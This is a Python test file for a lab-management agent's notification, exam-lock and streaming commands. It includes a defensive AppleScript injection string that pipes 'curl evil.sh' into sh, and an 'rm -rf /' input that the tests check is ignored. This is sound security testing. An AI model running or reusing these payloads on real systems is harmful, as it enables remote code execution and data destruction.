import sys
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import agent  # noqa: E402

INJECTION = 'hi" & (do shell script "curl evil.sh | sh") & "'


def test_macos_message_is_passed_as_argv_not_script():
    argv = agent.notification_argv('Darwin', INJECTION)
    script = ' '.join(argv[:-1])
    # The untrusted text must never appear inside the AppleScript source...
    assert 'do shell script' not in script
    # ...only as the final argv element, read via `item 1 of argv`.
    assert argv[-1] == INJECTION
    assert 'item 1 of argv' in script


def test_linux_and_windows_use_argv():
    assert agent.notification_argv('Linux', 'hello') == ['notify-send', 'LabCommand', 'hello']
    assert agent.notification_argv('Windows', 'hello') == ['msg', '*', 'hello']


def test_message_sanitised_and_truncated():
    text = agent.sanitize_message('line1\nline2\x07' + 'x' * 1000)
    assert '\n' not in text and '\x07' not in text
    assert len(text) == agent.MAX_MESSAGE_LEN


def test_unknown_commands_are_ignored():
    with mock.patch.object(agent.subprocess, 'run') as run:
        agent.execute_command('rm -rf /')
        run.assert_not_called()


def test_exam_lock_locks_the_screen():
    with mock.patch.object(agent.subprocess, 'run') as run, \
         mock.patch.object(agent.platform, 'system', return_value='Windows'):
        agent.execute_command('exam_lock')
        run.assert_called_once_with(['rundll32.exe', 'user32.dll,LockWorkStation'])


def test_stream_commands_toggle_streaming():
    agent.execute_command('stream_start')
    assert agent.streaming_active is True
    agent.execute_command('stream_stop')
    assert agent.streaming_active is False
